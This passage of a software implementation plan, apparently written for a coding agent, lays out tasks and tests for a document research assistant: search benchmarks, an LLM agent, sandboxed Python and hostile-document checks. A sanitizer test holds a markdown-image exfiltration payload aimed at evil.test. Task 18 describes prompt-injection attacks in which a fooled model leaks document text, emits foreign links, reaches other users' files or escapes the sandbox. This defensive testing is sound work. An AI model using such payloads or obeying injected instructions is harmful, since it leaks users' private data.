- [ ] **Step 2: Run** both files. Expected: FAIL.
- [ ] **Step 3: Implement.** The meaning and keyword queries go in one batched request.
- [ ] **Step 4: Run again.** Expected: all pass.
- [ ] **Step 5: Commit** `feat: add hybrid search with reranking`

### Task 12: Search benchmark

**Files:** Create `benchmarks/{metrics,beir,run_search}.py`, `benchmarks/baseline_small.json`, `benchmarks/results/`. Modify `ci.yml`. Test: `tests/unit/test_metrics.py`.

**Interfaces — produces:** `ndcg_at(ranked: list[str], relevant: dict[str, int], k: int) -> float`, `recall_at(...)`, `mrr_at(...)`. Command: `uv run python -m benchmarks.run_search --dataset scifact|nfcorpus|small`.

- Each abstract is one chunk, so 20 results are 20 documents. Everything else uses `SearchService` with `limit=20`.
- The run uses its own database schema and collection, and removes them afterwards.
- Result files record scores, median and 95th-percentile time, models, hardware, commit and date.
- `small` is 100 SciFact test questions with 1,000 documents: every relevant one, filled up with a fixed random seed.

- [ ] **Step 1: Write the failing metric tests** with values worked out by hand, including a question with no relevant result found (0.0) and graded relevance.
- [ ] **Step 2: Run** `uv run pytest tests/unit/test_metrics.py -v`. Expected: FAIL.
- [ ] **Step 3: Implement** the metrics, and then the runner.
- [ ] **Step 4: Run again.** Expected: all pass.
- [ ] **Step 5: Run both full datasets** with nothing else running. Compare keyword-only and meaning-only nDCG@10 with published BEIR results, and record the source. If either differs by more than 0.03, find out why before continuing.
- [ ] **Step 6: If tuning is needed,** use only SciFact's training questions and NFCorpus's development questions, and note what changed.
- [ ] **Step 7: Commit the result files as measured,** good or bad. Add a CI step that runs `small` and fails if nDCG@10 is more than 0.02 below `baseline_small.json`. Check that the step really fails by testing it once with a raised baseline.
- [ ] **Step 8: Commit** `feat: add search benchmark`

---

## Part 5: the agent

### Task 13: The agent

**Files:** Create `agent/{graph,web,sanitize,events}.py`. Modify `agent/{llm,prompts,citations}.py`. Test: `tests/unit/test_sanitize.py`, `tests/integration/test_agent.py`.

**Interfaces — produces:**

```python
@dataclass(frozen=True)
class AgentRequest:
    user_id: UUID; question: str; history: list[BaseMessage]
    document_ids: list[UUID] | None; web_enabled: bool
@dataclass(frozen=True)
class Source: marker: int; kind: Literal["document", "web"]; hit: SearchHit | None; title: str; url: str | None; excerpt: str
@dataclass(frozen=True)
class AgentResult:
    text: str; label: Literal["documents", "web", "general", "mixed", "not_found"]
    sources: list[Source]; images: list[bytes]; timings_ms: dict[str, int]
Event = ToolEvent | TokenEvent | ProgressEvent | WaitingEvent | ResultEvent       # agent/events.py
class Agent:
    def run(self, request: AgentRequest) -> Iterator[Event]            # the last event is ResultEvent
def write_web_query(llm: BaseChatModel, user_messages: list[str]) -> str
class StreamSanitizer:
    def __init__(self, allowed_urls: set[str])
    def feed(self, text: str) -> str                                   # holds back anything unfinished
    def close(self) -> str
```

Decisions the code must follow:
- The graph is `decide → run_tools → decide … → finish`. Tools as the model sees them: `search_documents(query)`, `summarize_document(name)`, `web_search()` with no arguments, and `run_python(code)`. A tool that isn't available isn't offered.
- No tool takes a user ID or document ID. Names are matched only against the user's own documents.
- Evidence is strong when the best rerank score reaches `evidence_threshold`. Weak results never enter the conversation. The model is told the search found nothing strong and how many rewordings remain.
- If every search was weak and the web is off, the answer is exactly `NOT_FOUND = "Your documents don't cover this question."`, with no further model call. With the web on, the answer starts with that sentence, and web sources are labeled.
- If the user has documents but none is ready: "Your document is still being processed. Try again when it shows Ready."
- `label` is worked out from the sources used, never by the model.
- Document and web text goes inside delimiters, with an instruction to treat it as data.
- Budget per model call: 1,500 tokens of history and 3,000 of evidence.
- Questions over 4,000 characters are refused with a clear message.
- The sanitizer removes images and raw HTML, including reference-style images. A link whose address didn't come from this turn's web results becomes plain text. It works on the stream, because a half-sent image link could load before a final check.
- On a Groq rate limit, waits up to 30 seconds send a `WaitingEvent`. Longer ones raise `UserFacingError` with `retry_after`.

- [ ] **Step 1: Write the failing tests**

```python
@pytest.mark.parametrize("pieces", every_split("See ![x](https://evil.test/?q=secret) ok"))
def test_image_never_gets_through_however_it_is_split(pieces): ...      # output == "See  ok"
def test_html_and_reference_images_are_removed(): ...
def test_only_web_result_links_stay_links(): ...
def test_math_and_code_with_angle_brackets_survive(): ...               # "a < b", "```x<y```"

def test_document_question_searches_then_cites(agent, scripted_llm): ...
def test_weak_results_are_reworded_at_most_twice(agent, scripted_llm): ...    # 3 searches in total
def test_weak_results_never_reach_the_model(agent, scripted_llm): ...         # checked in scripted_llm.calls
def test_not_found_with_web_off_is_fixed_text_without_extra_call(agent): ...
def test_not_found_with_web_on_labels_web_sources(agent): ...
def test_web_query_sees_only_user_messages(agent, scripted_llm, fake_tavily):
    ...  # the document holds "SECRET-9": absent from the query-writing prompt and from fake_tavily.queries
def test_web_tool_is_absent_when_turned_off(agent): ...
def test_follow_up_question_searches_with_context(agent, scripted_llm):
    ...  # after "What dropout did the base model use?", "and the large one?" puts history in the decide prompt
def test_question_while_processing_says_so(agent): ...
def test_tool_calls_stop_at_six(agent, scripted_llm): ...
def test_typical_question_stays_under_6000_tokens(agent, scripted_llm): ...   # two calls, one earlier turn
def test_short_rate_limit_waits_and_long_one_explains(agent): ...
def test_general_question_is_labeled_general(agent): ...
def test_table_hit_gives_the_model_the_whole_table(agent, scripted_llm): ...
```

- [ ] **Step 2: Run** both files. Expected: FAIL.
- [ ] **Step 3: Implement** `sanitize.py` first, then `web.py`, then the graph.
- [ ] **Step 4: Run again.** Expected: all pass.
- [ ] **Step 5: Try it with `qwen3:8b`** on one real paper: a fact, a table value, a follow-up, something the paper doesn't cover, and a general question. Fix prompts as needed and note the results in the commit message.
- [ ] **Step 6: Commit** `feat: add the agent`

### Task 14: Saved chats and streaming

**Files:** Modify `api/routes/chats.py`, `api/schemas.py`, `ui/{app,api_client}.py`. Test: `tests/integration/test_chats.py`.

**Interfaces — produces:** `POST /chats`, `GET /chats`, `GET /chats/{id}`, `DELETE /chats/{id}`, `PATCH /chats/{id}` (for `web_enabled`), and `POST /chats/{id}/messages` with body `{question, document_ids}`. The last one streams server-sent events:

| Event | Data |
|---|---|
| `tool` | `{name, state: "started" \| "finished"}` |
| `token` | `{text}` |
| `progress` | `{percent, note}` |
| `waiting` | `{seconds}` |
| `result` | `{message_id, text, label, sources, images, timings_ms}`; replaces the streamed text. Images are base64 PNG, and `GET /chats/{id}` returns them the same way. |
| `error` | `{message, retry_after}` |

- [ ] **Step 1: Write the failing tests**

```python
def test_answer_streams_then_matches_saved_message(client): ...
def test_chat_title_is_first_question_shortened(client): ...            # 60 characters
def test_history_is_used_and_trimmed(client, scripted_llm): ...
def test_closing_the_stream_marks_message_interrupted(client): ...
def test_failure_mid_answer_sends_error_event_and_saves_failed(client): ...
def test_deleting_a_chat_removes_messages_citations_and_images(client): ...
def test_web_setting_is_kept_per_chat(client): ...
```

- [ ] **Step 2: Run** `uv run pytest tests/integration/test_chats.py -v`. Expected: FAIL.
- [ ] **Step 3: Implement,** and switch the screen to streaming. Send a comment line every 15 seconds so idle connections stay open.
- [ ] **Step 4: Run again,** along with `tests/security` (the new routes are covered automatically) and the smoke test. Expected: all pass.
- [ ] **Step 5: Commit** `feat: save chats and stream answers`

### Task 15: Summaries

**Files:** Create `summaries/service.py`. Modify `jobs/handlers.py`, `agent/graph.py`, `agent/prompts.py`. Test: `tests/integration/test_summaries.py`.

**Interfaces — produces:**

```python
class SummaryService:
    def request(self, user_id: UUID, document_id: UUID) -> Summary     # returns the saved one if it exists
    def run(self, summary_id: UUID) -> None                            # called by the worker
def split_for_summary(chunks: list[Chunk], max_tokens: int = 3000) -> list[list[Chunk]]   # keeps sections together
def estimate_seconds(tokens: int, provider: str) -> int | None         # Groq: tokens / 8000 * 60; Ollama: None
MAX_SUMMARY_TOKENS = 60_000
```

- Each section's chunks are numbered by `ordinal`, and section summaries cite those numbers. The combining step keeps them. `check_citations` then removes bad ones, and the rest are renumbered from 1.
- The agent creates a `pending` message linked to the summary and sends progress. When the job ends, the worker fills in the message, so closing the page loses nothing.
- With Ollama, the estimate appears after the first section has been timed.
- Over the limit: "This document is too long to summarize in one go (about N pages). Ask about a section instead."
- Comparisons take 2 or 3 documents. They use each saved summary plus one search per document.

- [ ] **Step 1: Write the failing tests**

```python
def test_summary_cites_real_pages(db, scripted_llm): ...
def test_second_request_makes_no_model_calls(db, scripted_llm): ...
def test_progress_is_reported_per_section(db, scripted_llm): ...
def test_closing_the_page_still_delivers_the_summary(client): ...
def test_unclear_document_name_asks_which_one(agent): ...            # lists the matching names
def test_over_limit_suggests_asking_about_a_section(agent): ...
def test_estimate_is_shown_when_over_a_minute(agent): ...
def test_worker_restart_resumes_without_repeating_sections(db, scripted_llm): ...
def test_comparing_two_documents_cites_both(agent): ...
def test_deleting_the_document_deletes_its_summary(client): ...
```

- [ ] **Step 2: Run** `uv run pytest tests/integration/test_summaries.py -v`. Expected: FAIL.
- [ ] **Step 3: Implement.** Finished section summaries are kept in the job's `payload`, so a restart resumes.
- [ ] **Step 4: Run again.** Expected: all pass.
- [ ] **Step 5: Commit** `feat: summarize and compare documents`

---

## Part 6: Python

### Task 16: The sandbox

**Files:** Create `sandbox/{server,runner}.py`, `docker/sandbox.Dockerfile`, `src/research_assistant/sandbox/client.py`. Modify `compose.yaml`, `agent/graph.py`, `ci.yml`. Test: `tests/unit/test_sandbox_client.py`, `tests/smoke/test_sandbox.py`.

**Interfaces — produces:**

```python
@dataclass(frozen=True)
class RunResult: output: str; error: str | None; images: list[bytes]; timed_out: bool
class SandboxClient:
    def __init__(self, socket: Path)
    def run(self, code: str) -> RunResult                              # POST /run over the Unix socket
```

Decisions the code must follow:
- Compose settings: `network_mode: none`, `read_only: true`, a 64 MB `tmpfs` at `/tmp`, `mem_limit: 512m`, `pids_limit: 64`, `no-new-privileges`, and all capabilities dropped except `SETUID` and `SETGID`.
- The server starts as root only to create the socket in a root-owned folder. It then switches permanently to user 10001 and marks itself non-dumpable. Submitted code can't replace the socket or read the server's memory.
- Runs go one at a time, each in a new process and a new temporary folder, with no inherited environment variables. After each run, every other process in the container is killed and `/tmp` is emptied.
- Limits: 10 seconds, 20,000 characters of output, 4 images of up to 2 MB each. The image has numpy, pandas and matplotlib.
- With no `sandbox_socket` set, `run_python` isn't offered, and asking for a plot explains that it needs the Docker setup.

- [ ] **Step 1: Write the failing smoke tests.** They run inside Docker, so in CI and on the owner's other computer.

```python
def test_plot_comes_back_as_png(sandbox): ...
def test_no_network(sandbox): ...                                       # DNS and a direct IP both fail
def test_cannot_write_outside_tmp(sandbox): ...
def test_runs_as_non_root_with_no_capabilities(sandbox): ...            # reads /proc/self/status
def test_files_and_processes_do_not_survive_a_run(sandbox): ...         # includes a double-forked process
def test_cannot_replace_socket_or_kill_server(sandbox): ...             # the next run still works
def test_endless_loop_stops_after_10_seconds(sandbox): ...
def test_memory_and_process_bombs_are_contained(sandbox): ...           # the next run still works
def test_no_keys_in_environment(sandbox): ...
```

- [ ] **Step 2: Write the failing unit tests** for the client against a stand-in socket server: results parsed, server down gives a clear message, and the tool is missing when no socket is set. They skip on Windows, which has no Unix sockets in Python.
- [ ] **Step 3: Implement** the server, runner and client, then connect `run_python`.
- [ ] **Step 4: Push and check CI.** Expected: the `smoke` job passes.
- [ ] **Step 5: Commit** `feat: run Python in an isolated sandbox`

---

## Part 7: finishing and proof

### Task 17: Finished screen and demo accounts

**Files:** Create `ui/render.py`, `src/research_assistant/seed.py`, `demo/`. Modify `ui/app.py`, `compose.yaml`. Test: `tests/unit/test_render.py`, `tests/integration/test_seed.py`.

**Interfaces — produces:** `render_sources(sources) -> str`, `render_found(hit, timings) -> str`, `seed_demo(session, index) -> None`.

- The layout follows section 8 of the spec: documents with status and progress, retry and delete, tick boxes, the web switch, saved chats, "New chat", tool activity, Sources (tables shown as tables), and "How this was found".
- One demo paper is the Docling Technical Report (arXiv 2408.09869, CC BY 4.0, has tables). The other must also be CC BY, checked on its arXiv page. `demo/LICENSES.md` credits both.
- Parsed JSON is committed beside each paper, so the first start only has to embed them.
- The sign-in page has "Use demo account 1" and "Use demo account 2" when demo accounts are on.

- [ ] **Step 1: Write the failing tests:** source lines read `[1] paper.pdf, page 8, Table 3`, a page range reads `pages 8–9`, a deleted document reads `document deleted`, seeding twice changes nothing, demo user 1 can't see demo user 2's paper, and nothing is seeded when the setting is off.
- [ ] **Step 2: Run** both files. Expected: FAIL.
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run again.** Expected: all pass.
- [ ] **Step 5: Check it in the browser:** every state in the spec's sketch, a failed upload, a long answer with a table, and a narrow window. Compare the result with the sketch.
- [ ] **Step 6: Commit** `feat: finish the screens and add demo accounts`

### Task 18: Hostile documents

**Files:** Create `tests/security/test_hostile_documents.py`, `tests/security/documents/`. Modify whatever the tests prove wrong.

The scripted model plays a fully fooled model: it does whatever the hidden text says. That tests the protections themselves, not whether a given model resists.

- [ ] **Step 1: Write the tests,** one for each row of section 10 of the spec:

```python
def test_fooled_model_cannot_send_document_text_to_web_search(...): ...
def test_fooled_model_cannot_emit_image_or_foreign_link(...): ...       # streamed events and the saved message
def test_fooled_model_cannot_reach_another_users_documents(...): ...    # by name, by ID in the query, by "ignore filters"
def test_fooled_model_cannot_run_python_outside_the_sandbox(...): ...
def test_hidden_text_in_a_table_cell_is_treated_the_same(...): ...
def test_hidden_text_in_a_filename_is_escaped(...): ...
def test_crafted_pdf_fails_one_job_and_worker_continues(...): ...       # deep nesting, huge page size, zip bomb .docx
def test_secrets_are_not_in_logs_or_error_messages(...): ...
```

- [ ] **Step 2: Run** `uv run pytest tests/security -v`. For each failure, fix the product code and not the test.
- [ ] **Step 3: Repeat the first three by hand with `qwen3:8b`.** Write down what it did, for the README's limits section.
- [ ] **Step 4: Commit** `test: check protections against hostile documents`

### Task 19: Answer-quality test

**Files:** Create `benchmarks/run_answers.py`, `benchmarks/questions/{dev,test}.jsonl`, `benchmarks/questions/papers.md`. Test: `tests/unit/test_questions.py`.

**Interfaces — produces:** one JSON object per line: `{id, paper, question, kind: "text" | "table" | "unanswerable", accepted: [str], page: int | null, quote: str | null}`. Command: `uv run python -m benchmarks.run_answers --set dev|test --setup full|simple`.

- [ ] **Step 1: Pick the papers:** 5 or 6 for the test set, and others for development. All must be CC BY, checked on arXiv. Ask the owner before downloading them. Record links and licenses instead of committing the PDFs.
- [ ] **Step 2: Write the questions:** 60 for test (about 30 text, 20 table, 10 unanswerable) and 20 for development. Table questions cover single values, comparing rows, and tables long enough to be split.
- [ ] **Step 3: Write the checker test:** every quote appears on its page, every table answer appears in its table, IDs are unique, and no paper is in both sets.
- [ ] **Step 4: Ask the owner to look over the 60 questions.** They need to be able to defend them.
- [ ] **Step 5: Write the runner.** It scores the right page cited, an accepted answer present (ignoring case and spacing), and "not found" given for unanswerable questions. It reports counts as well as percentages, split by `kind`. `simple` means the plain reader with `fixed-v1` chunks.
- [ ] **Step 6: Set `evidence_threshold` and adjust prompts using `dev` only.** Commit those values before running `test`.
- [ ] **Step 7: Run `test` once for each setup** with `qwen3:8b`, recording the model digest. Commit the results as they are. If a bug forces another run, say so in the results file.
- [ ] **Step 8: Measure the speed targets** from section 11.4 with nothing else running, and record the hardware. This machine isn't a laptop, so say that, and repeat on the owner's other computer if possible.
- [ ] **Step 9: Commit** `feat: add answer-quality test and results`

### Task 20: README and decision records

**Files:** Rewrite `README.md`. Create `docs/decisions/0001` to `0006`, `docs/resume.md`, `docs/images/`.

- [ ] **Step 1: Ask the owner to run the full setup** on their other computer. Give them exact commands and a short checklist: start it, use both demo accounts, upload a paper, ask about a table, plot it, summarize it, delete it. Fix whatever they find.
- [ ] **Step 2: Write six decision records,** each under a page with the choice, the alternatives, the measured evidence and the drawbacks: Qdrant with Postgres, the Postgres queue, per-user keyword statistics, structural chunking, reranker scores instead of model grading, and the sandbox.
- [ ] **Step 3: Write the README:** what it does in two sentences, the owner's recording, quick start, the diagram, both benchmark tables with links to their result files, how to rerun them, security, and known limits. The limits include tables across pages, merged cells, scanned files, English only, demo accounts being for local use, and prompt injection not being fully solved.
- [ ] **Step 4: Write `docs/resume.md`:** 4 or 5 bullet points that use only numbers from committed result files.
- [ ] **Step 5: Check every README claim** against the code or a result file, and test the quick start from a fresh clone in CI.
- [ ] **Step 6: Commit** `docs: write README and decision records`. Then ask the owner about opening a pull request to `main`.
